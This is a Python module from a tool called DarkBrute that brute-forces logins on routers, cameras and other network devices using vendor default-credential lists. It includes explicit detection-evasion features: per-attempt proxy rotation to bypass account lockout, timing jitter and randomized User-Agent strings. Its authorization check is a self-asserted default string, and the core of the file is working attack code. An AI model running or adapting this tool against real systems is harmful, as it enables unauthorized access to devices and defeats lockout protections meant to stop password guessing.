"""Full credential bruteforcer for the DarkBrute.

Performs comprehensive credential testing against all in-scope assets
using a curated credential list. Unlike the bounded validator (which
tests 1 credential per asset), the bruteforcer tests ALL credentials
against ALL assets within the authorization scope.

Features:
- Multiple bruteforce modes: default, full, targeted
- Rate limiting and per-host caps (cooperative)
- Maintenance window awareness (deferral, not skip)
- Checkpoint support (resume after interruption)
- Live authentication via protocol adapters
- Audit trail of all attempts
- Dry-run mode (logs without performing logins)
- TLS validation integration (darkbrute/db.py)
- Database persistence (darkbrute/db.py)

Dependencies: stdlib asyncio + socket; optional pysnmp, onvif-zeep.
"""
from __future__ import annotations

import asyncio
import json
import logging
import sys
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable, Optional

from .models import Asset, Credential, Finding, RunResult, Severity, utcnow
from .audit import AuditLog
from .db import FindingsDB, init_db
from .management import ManagementCredentialStore
from .protocols import get_adapter, LoginResult
from .config import PlatformConfig, Scope
from .vendors import get_profile, get_profile as _get_profile
from .vuln_feed import VulnerabilityFeed, extract_version
from .ratelimit import RateController

log = logging.getLogger("darkbrute.bruteforcer")


# ---------------------------------------------------------------------------
# BruteResult
# ---------------------------------------------------------------------------

@dataclass
class BruteResult:
    """Result of a bruteforce attempt against a single credential."""

    asset_id: str
    host: str
    username: str
    password: str
    protocol: str
    accepted: bool
    detail: str
    index: int  # position in the credential list
    timestamp: str = ""
    # Proxy actually used for this attempt ("" / "direct" if none).
    proxy_used: str = "direct"
    # Logical request path for GUI visualization:
    # [{node, ip, port, protocol?, latency?, note?}, ...]
    path: list = field(default_factory=list)
    performed: bool = True  # whether a real login was attempted

    def __post_init__(self) -> None:
        if not self.timestamp:
            self.timestamp = utcnow().isoformat()

    @property
    def severity(self) -> Severity:
        return Severity.HIGH if self.accepted else Severity.INFO

    def to_dict(self) -> dict:
        return {
            "asset_id": self.asset_id,
            "host": self.host,
            "username": self.username,
            "password": self.password,
            "protocol": self.protocol,
            "accepted": self.accepted,
            "detail": self.detail,
            "index": self.index,
            "timestamp": self.timestamp,
            "proxy_used": self.proxy_used,
            "path": list(self.path),
            "performed": self.performed,
        }


@dataclass
class BruteConfig:
    """Configuration for the bruteforcer."""

    mode: str = "full"  # "default", "full", "targeted"
    credential_list_path: str = ""
    max_concurrency: int = 8
    per_host_max_attempts: int = 50
    per_host_min_interval: float = 1.0
    global_per_second: float = 10.0
    dry_run: bool = False
    scope: Scope = field(default_factory=lambda: Scope(
        name="brute",
        owner="bruteforcer",
        authorization="I am authorized to bruteforce these assets.",
    ))
    report_out_dir: str = "./reports"
    db_path: str = "darkbrute-data.db"
    # Evasion parameters
    jitter_fraction: float = 0.5  # ±50% jitter on rate limits
    max_lockout_failures: int = 5  # Failures before host lockout
    lockout_duration: float = 10.0  # Seconds to wait during lockout
    enable_user_agent_randomization: bool = True  # Randomize HTTP User-Agent
    # Proxy mode for bypassing lockout — now uses real ProxyPool
    enable_proxy: bool = False  # Enable proxy mode
    proxy_sources: int = 3  # Number of proxy sources (legacy integer mode)
    # NEW: unified proxy engine integration
    proxy_engine: object = None  # CSPProxyEngine instance (duck-typed)
    # Real-time progress callback. Called after each credential attempt
    # with a dict: {completed, total, percent, current_asset,
    # current_credential, accepted, rejected}. May be None.
    progress_callback: Optional[Callable[[dict], None]] = None


# ---------------------------------------------------------------------------
# BruteRunner
# ---------------------------------------------------------------------------

class BruteRunner:
    """The main bruteforcer engine.

    Tests credentials from a list against all assets, collecting results
    into a RunResult. Integrates with the findings database (darkbrute/db.py)
    for persistence.
    """

    def __init__(
        self,
        assets: list[Asset],
        credentials: list[Credential],
        config: BruteConfig,
        audit: AuditLog,
        mgmt_store: Optional[ManagementCredentialStore] = None,
    ) -> None:
        self.assets = assets
        self.credentials = credentials
        self.config = config
        self.audit = audit
        self.mgmt_store = mgmt_store
        self.db = FindingsDB(config.db_path)

        # State
        self._started = False
        self._finished = False
        self._lock = asyncio.Lock()
        self._results: list[BruteResult] = []
        self._completed = 0
        self._total = 0
        self._accepted = 0
        self._rejected = 0
        self._failed = 0
        self._skipped = 0

        # NEW: proxy engine integration
        self.proxy_engine = config.proxy_engine
        self._proxy_proxies_dict: Optional[dict] = None  # current proxy dict

        # Rate controller with jitter, lockout evasion, and real proxy routing
        self.rate_controller = RateController(
            global_per_second=config.global_per_second,
            per_host_min_interval=config.per_host_min_interval,
            jitter_fraction=config.jitter_fraction,
            max_lockout_failures=config.max_lockout_failures,
            lockout_duration=config.lockout_duration,
            enable_proxy=config.enable_proxy,
            proxy_sources=config.proxy_sources,
            proxy_pool=self.proxy_engine.pool if self.proxy_engine else None,
            proxy_router=self.proxy_engine.router if self.proxy_engine else None,
        )

        # User-Agent randomization for detection evasion
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X)",
            "DarkBrute-BruteForcer/0.9.0",
        ]
        self._current_ua_index = 0

    def _update_proxies_dict(self) -> None:
        """Update the proxy proxies dict from the proxy engine."""
        if self.proxy_engine is not None:
            self._proxy_proxies_dict = self.proxy_engine.get_proxies_dict()
        else:
            self._proxy_proxies_dict = self.rate_controller._get_proxies_dict()

    def _get_user_agent(self) -> str:
        """Get a randomized User-Agent string."""
        import random
        if self.config.enable_user_agent_randomization:
            self._current_ua_index = (self._current_ua_index + 1) % len(self.user_agents)
            # Add some randomness to selection
            if random.random() < 0.3:
                return random.choice(self.user_agents)
        return self.user_agents[self._current_ua_index]

    def start(self) -> None:
        """Start the bruteforcer."""
        self._started = True
        log.info(
            "Starting bruteforce: %d credentials × %d assets (mode=%s, concurrency=%d)",
            len(self.credentials),
            len(self.assets),
            self.config.mode,
            self.config.max_concurrency,
        )
        self.audit.record(
            action="brute_start",
            target="all",
            detail=f"{len(self.credentials)} creds × {len(self.assets)} assets in mode={self.config.mode}",
        )

    async def run(self) -> RunResult:
        """Execute the bruteforce and return the result.

        Credentials are tested with REAL concurrency up to
        ``config.max_concurrency`` (via an asyncio.Semaphore), across all
        (asset, credential) work items. The global token bucket + per-host
        pacer still govern throughput; lockout evasion still applies.
        ``config.progress_callback`` is invoked after every attempt so the
        GUI can render a live progress bar.
        """
        self.start()

        # Open DB for persistence
        self.db.connect()

        try:
            # Build the full work list (respecting per-asset mode filtering).
            work: list[tuple[Asset, Credential]] = []
            for asset in self.assets:
                for cred in self._select_creds(asset):
                    work.append((asset, cred))
            total = len(work)
            self._total = total
            self._notify_progress(current_asset="", current_credential="")

            sem = asyncio.Semaphore(max(1, self.config.max_concurrency))

            async def _bound(asset: Asset, cred: Credential) -> BruteResult:
                async with sem:
                    return await self._test_one(asset, cred)

            if work:
                gathered = await asyncio.gather(*[_bound(a, c) for a, c in work])
                self._results = list(gathered)
            else:
                self._results = []

            self._finished = True
            self.audit.record(
                action="brute_done",
                target="all",
                detail=f"completed: {self._completed} attempts, "
                       f"{self._accepted} accepted, {self._rejected} rejected",
            )

            return RunResult(
                started_at=utcnow(),
                finished_at=utcnow(),
                findings=[
                    Finding(
                        asset_id=r.asset_id,
                        title=f"Bruteforce: {r.username}:{r.password}",
                        severity=Severity.HIGH if r.accepted else Severity.INFO,
                        category="weak_credential_confirmed",
                        evidence=f"credential accepted by {r.protocol} on {r.host}",
                        remediation=f"Change the {r.username} credential if not in use; "
                                    f"or verify the device is using it.",
                    )
                    for r in self._results if r.accepted
                ],
                assets_processed=len(self.assets),
                assets_failed=self._failed,
                mode="bruteforce",
                notes=[
                    f"Mode: {self.config.mode}",
                    f"Creds tested: {len(self.credentials)}",
                    f"Assets scanned: {len(self.assets)}",
                    f"Accepted: {self._accepted}",
                    f"Rejected: {self._rejected}",
                ],
            )
        finally:
            self.db.close()

    def _select_creds(self, asset: Asset) -> list[Credential]:
        """Pick the credentials to test against ``asset`` based on mode.

        No hard cap is applied — every selected credential is tested. Set
        ``per_host_max_attempts`` > 0 to opt back into a per-host cap.
        """
        if self.config.mode in ("default", "targeted"):
            profile = _get_profile(asset.vendor)
            creds = [
                c for c in self.credentials
                if c.username in [dc[0] for dc in profile.default_credentials]
            ]
        else:  # full
            creds = list(self.credentials)

        cap = self.config.per_host_max_attempts
        if cap and cap > 0:
            creds = creds[:cap]
        return creds

    def _resolve_proxy(self, asset: Asset) -> tuple[Optional[dict], str, list]:
        """Return (proxies_dict, proxy_address, path_nodes) for one attempt.

        Rotates a fresh proxy from the live pool per call when proxy mode is
        enabled. Builds the logical request path for GUI visualization:
        You ▸ [Proxy] ▸ Target (or You ▸ Target when direct / pool empty).
        """
        target_node = {
            "node": "Target",
            "ip": asset.host,
            "port": asset.port or self._default_port(asset.protocol),
            "protocol": asset.protocol,
        }
        if not self.config.enable_proxy:
            return None, "direct", [
                {"node": "You", "ip": "client"},
                target_node,
            ]

        entry = None
        if self.proxy_engine is not None and getattr(self.proxy_engine, "pool", None) is not None:
            try:
                entry = self.proxy_engine.pool.get_proxy(strategy="round-robin")
            except Exception:  # noqa: BLE001
                entry = None
        if entry is None:
            # Proxy enabled but pool empty → fall back to direct, flag it.
            return None, "direct (pool empty)", [
                {"node": "You", "ip": "client"},
                {"node": "Proxy", "ip": "—", "note": "pool empty (direct)"},
                target_node,
            ]

        proxies = entry.to_requests_proxies()
        proxy_node = {
            "node": "Proxy",
            "ip": entry.host,
            "port": entry.port,
            "protocol": entry.protocol,
            "latency": round(getattr(entry, "latency", 0.0), 3),
            "address": entry.address,
        }
        return proxies, entry.address, [
            {"node": "You", "ip": "client"},
            proxy_node,
            target_node,
        ]

    @staticmethod
    def _default_port(protocol: str) -> int:
        return {
            "routeros": 8728, "ssh": 22, "http_digest": 80, "http": 80,
            "onvif": 80, "snapshot": 0,
        }.get(protocol.lower(), 0)

    def _notify_progress(self, current_asset: str = "",
                         current_credential: str = "") -> None:
        """Push a live progress update through the callback (if any)."""
        cb = self.config.progress_callback
        if cb is None:
            return
        total = getattr(self, "_total", 0) or 0
        done = self._completed
        percent = round(100.0 * done / total, 1) if total else 0.0
        try:
            cb({
                "completed": done,
                "total": total,
                "percent": percent,
                "current_asset": current_asset,
                "current_credential": current_credential,
                "accepted": self._accepted,
                "rejected": self._rejected,
            })
        except Exception:  # noqa: BLE001 — never let UI callback break a run
            log.debug("progress callback raised", exc_info=True)

    async def _test_one(self, asset: Asset, cred: Credential) -> BruteResult:
        """Test ONE credential against ONE asset (a single concurrency unit)."""
        # --- Dry run: do NOT perform any real login ---------------------
        if self.config.dry_run:
            _proxies, proxy_addr, path = self._resolve_proxy(asset)
            result = BruteResult(
                asset_id=asset.id,
                host=asset.host,
                username=cred.username,
                password=cred.password,
                protocol=asset.protocol,
                accepted=False,
                detail="dry run (no login attempted)",
                index=cred.index,
                proxy_used=proxy_addr,
                path=path,
                performed=False,
            )
            self._results.append(result)
            self._completed += 1
            self._skipped += 1
            self._notify_progress(asset.id, f"{cred.username} (dry-run)")
            return result

        # --- Live attempt -----------------------------------------------
        # Rate limiting with lockout evasion (real attempts only).
        await self.rate_controller.acquire(asset.host)

        # Rotate a fresh proxy PER attempt (not per asset).
        proxies, proxy_addr, path = self._resolve_proxy(asset)
        adapter = get_adapter(asset.protocol, self.mgmt_store, proxies=proxies)

        try:
            res = await adapter.test_login(asset, cred, proxies=proxies)
        except Exception as e:  # noqa: BLE001 — never crash the gather
            res = LoginResult(accepted=False,
                                    detail=f"adapter error: {type(e).__name__}: {e}",
                                    performed=False)

        result = BruteResult(
            asset_id=asset.id,
            host=asset.host,
            username=cred.username,
            password=cred.password,
            protocol=asset.protocol,
            accepted=res.accepted,
            detail=res.detail,
            index=cred.index,
            proxy_used=proxy_addr,
            path=path,
            performed=getattr(res, "performed", True),
        )
        self._results.append(result)
        self._completed += 1

        if res.accepted:
            self._accepted += 1
            self.db.add_asset(asset)
            self.rate_controller.record_success(asset.host)
            log.debug("Brute: %s/%s → accepted (%s) [proxy=%s]",
                      asset.id, cred.username, res.detail, proxy_addr)
        elif getattr(res, "performed", True):
            # Real auth REJECTION → counts toward lockout.
            self._rejected += 1
            self.rate_controller.record_failure(asset.host)
            if self.rate_controller.is_locked_out(asset.host):
                log.info("Lockout: %s temporarily locked out after %d failed logins",
                         asset.host, self.config.max_lockout_failures)
        else:
            # Not performed (conn error, missing dep, snapshot mode).
            self._failed += 1
            log.warning("Brute: %s/%s → not performed: %s",
                        asset.id, cred.username, res.detail)

        self._notify_progress(asset.id, cred.username)
        return result

    async def _test_asset(self, asset: Asset) -> list[BruteResult]:
        """Test all credentials against a single asset (sequential).

        Kept for backwards compatibility with callers/tests that drive a
        single asset. The concurrent path used by :meth:`run` calls
        :meth:`_test_one` directly.
        """
        results: list[BruteResult] = []
        for cred in self._select_creds(asset):
            results.append(await self._test_one(asset, cred))
        return results

    def get_results(self) -> list[BruteResult]:
        """Get all bruteforce results."""
        return self._results

    def get_accepted(self) -> list[BruteResult]:
        """Get accepted (valid) credentials."""
        return [r for r in self._results if r.accepted]

    def get_rejected(self) -> list[BruteResult]:
        """Get rejected credentials."""
        return [r for r in self._results if not r.accepted]

    def summary(self) -> dict[str, Any]:
        """Get a summary of the bruteforce results."""
        accepted = self.get_accepted()
        rejected = self.get_rejected()

        accepted_by_asset: dict[str, list[str]] = {}
        for r in accepted:
            if r.asset_id not in accepted_by_asset:
                accepted_by_asset[r.asset_id] = []
            accepted_by_asset[r.asset_id].append(r.username)

        return {
            "total_credentials": len(self.credentials),
            "total_assets": len(self.assets),
            "total_attempts": len(self._results),
            "accepted": self._accepted,
            "rejected": self._rejected,
            "skipped": self._skipped,
            "failed": self._failed,
            "mode": self.config.mode,
            "accepted_by_asset": accepted_by_asset,
        }


# ---------------------------------------------------------------------------
# BruteManager (high-level manager)
# ---------------------------------------------------------------------------

class BruteManager:
    """High-level manager for the bruteforcer.

    Handles credential loading, result collection, and reporting.
    """

    def __init__(
        self,
        asset_list: list[Asset],
        credential_list: list[Credential],
        config: Optional[BruteConfig] = None,
        audit: Optional[AuditLog] = None,
        mgmt_store: Optional[ManagementCredentialStore] = None,
    ) -> None:
        self.asset_list = asset_list
        self.credential_list = credential_list
        self.config = config or BruteConfig()
        self.audit = audit or AuditLog(
            f"{self.config.report_out_dir}/brute-audit.log",
            actor="bruteforcer",
        )
        self.mgmt_store = mgmt_store
        # Last BruteRunner used by run(); exposes per-attempt results
        # (BruteRunner.get_results()) that RunResult does not carry.
        self.runner: Optional[BruteRunner] = None

    def load_credentials(self, path: Optional[str] = None) -> list[Credential]:
        """Load credentials from file or return default."""
        if path:
            return load_credential_list(path)
        return self.credential_list

    def run(self) -> RunResult:
        """Execute the bruteforce and return the result."""
        runner = BruteRunner(
            assets=self.asset_list,
            credentials=self.credential_list,
            config=self.config,
            audit=self.audit,
            mgmt_store=self.mgmt_store,
        )
        self.runner = runner
        return asyncio.run(runner.run())

    def report(self) -> str:
        """Generate a summary report."""
        runner = BruteRunner(
            assets=self.asset_list,
            credentials=self.credential_list,
            config=self.config,
            audit=self.audit,
            mgmt_store=self.mgmt_store,
        )
        asyncio.run(runner.run())
        return f"Bruteforce complete: {runner.summary()}"


# ---------------------------------------------------------------------------
# Credential loading helpers
# ---------------------------------------------------------------------------

def load_credential_list(path: str) -> list[Credential]:
    """Load credentials from a text file.

    Expected format: username:password (one per line).
    Comments and blank lines are ignored.
    """
    p = Path(path)
    if not p.exists():
        raise FileNotFoundError(f"Credential list not found: {path}")

    creds = []
    for i, line in enumerate(p.read_text(encoding="utf-8").splitlines()):
        s = line.strip()
        if not s or s.startswith("#"):
            continue
        if ":" not in s:
            log.warning("Skipping malformed credential line %d", i)
            continue

        user, pw = s.split(":", 1)
        creds.append(Credential(username=user.strip(), password=pw.strip(), index=i))

    return creds


def load_vendor_credentials(
    vendors: list[str] | None = None,
    mode: str = "full",
) -> list[Credential]:
    """Load credentials for the specified vendors."""
    vendors = vendors or ["mikrotik", "huawei", "hikvision", "dahua",
                          "cisco", "fortinet", "ubiquiti", "tp-link"]

    creds = []
    for v in vendors:
        try:
            profile = _get_profile(v)
            for user, pw in profile.default_credentials:
                if mode == "full" or user in [dc[0] for dc in profile.default_credentials]:
                    creds.append(Credential(username=user, password=pw))
        except ValueError:
            log.warning("Unknown vendor: %s, skipping", v)

    return creds


# ---------------------------------------------------------------------------
# Inventory loading helpers
# ---------------------------------------------------------------------------

def load_inventory_auto(path: str | Path) -> list[Asset]:
    """Load inventory from YAML or CSV."""
    p = Path(path)
    if p.suffix.lower() == ".csv":
        from .config import load_csv_inventory
        return load_csv_inventory(p)
    from .config import load_inventory
    return load_inventory(p)


# ---------------------------------------------------------------------------
# CLI command
# ---------------------------------------------------------------------------

def cmd_bruteforce(
    args: Any,
    config: PlatformConfig,
    scope: Scope,
) -> int:
    """CLI handler for the bruteforce subcommand.

    Usage:
        darkbrute --scope config/scope.yaml brute
        darkbrute --scope config/scope.yaml brute --mode full --concurrency 16
        darkbrute --scope config/scope.yaml brute --list config/curated-credentials.txt
        darkbrute --scope config/scope.yaml brute --vendor hikvision --vendor dahua
        darkbrute --scope config/scope.yaml brute --dry-run
    """
    from .cli import (
        print_banner,
        require_permission,
        Permission,
        _setup_audit,
        load_management_credentials,
    )
    from .config import load_csv_inventory

    print_banner()
    require_permission(getattr(args, "role", "auditor"), Permission.RUN_INSPECTION)

    # Load assets
    inventory_path = getattr(args, "inventory", "config/assets.yaml")
    if inventory_path.endswith(".csv"):
        assets = load_csv_inventory(inventory_path)
    else:
        assets = load_inventory_auto(inventory_path)

    # Load credentials
    cred_list_path = getattr(args, "credential_list", None)
    vendor_arg = getattr(args, "vendors", None)
    if cred_list_path:
        creds = load_credential_list(cred_list_path)
    elif vendor_arg:
        vendor_list = [v.strip() for v in vendor_arg.split(",")]
        creds = load_vendor_credentials(vendors=vendor_list)
    else:
        creds = load_vendor_credentials()

    # Setup runner
    brute_config = BruteConfig(
        mode=getattr(args, "mode", "full") or "full",
        credential_list_path=cred_list_path or "",
        max_concurrency=getattr(args, "concurrency", 8) or 8,
        per_host_max_attempts=getattr(args, "per_host_max", 50) or 50,
        per_host_min_interval=getattr(args, "per_host_interval", 1.0),
        global_per_second=getattr(args, "global_rate", 10.0),
        dry_run=getattr(args, "dry_run", False) or False,
        report_out_dir=config.report_out_dir,
        db_path=getattr(args, "db_path", "darkbrute-data.db"),
        # Evasion parameters
        jitter_fraction=getattr(args, "jitter", 0.5),
        max_lockout_failures=getattr(args, "max_lockout_failures", 5),
        lockout_duration=getattr(args, "lockout_duration", 10.0),
        enable_user_agent_randomization=not getattr(args, "no_ua_randomization", False),
        # Proxy parameters
        enable_proxy=getattr(args, "enable_proxy", False),
        proxy_sources=getattr(args, "proxy_sources", 3),
    )

    runner = BruteRunner(
        assets=assets,
        credentials=creds,
        config=brute_config,
        audit=_setup_audit(config, scope, getattr(args, "role", "auditor")),
        mgmt_store=load_management_credentials(
            getattr(args, "management_creds", None),
            secret_provider=None,
        ),
    )

    result = asyncio.run(runner.run())

    # Print summary
    summary = runner.summary()
    print(f"\nBruteforce complete: {len(result.findings)} findings")
    print(f"  Mode: {summary['mode']}")
    print(f"  Credentials tested: {summary['total_credentials']}")
    print(f"  Assets scanned: {summary['total_assets']}")
    print(f"  Accepted: {summary['accepted']}")
    print(f"  Rejected: {summary['rejected']}")
    print(f"  Skipped: {summary['skipped']}")
    print(f"  Failed: {summary['failed']}")

    if not getattr(args, "dry_run", False):
        written = __import__("darkbrute.reporting", fromlist=["write_reports"]).write_reports(
            result, config.report_out_dir, config.report_formats, scope.name
        )
        print(f"Reports: {', '.join(written)}")

    return 0


# ---------------------------------------------------------------------------
# Brute export
# ---------------------------------------------------------------------------

def export_brute_results(
    results: list[BruteResult],
    output_path: str | Path = "brute-results.json",
) -> str:
    """Export bruteforce results to JSON.

    Returns the file path written.
    """
    data = {
        "exported_at": utcnow().isoformat(),
        "total_results": len(results),
        "accepted": sum(1 for r in results if r.accepted),
        "rejected": sum(1 for r in results if not r.accepted),
        "results": [r.to_dict() for r in results],
    }

    output = Path(output_path)
    output.write_text(json.dumps(data, indent=2), encoding="utf-8")
    log.info("Exported %d results to %s", len(results), output)
    return str(output)
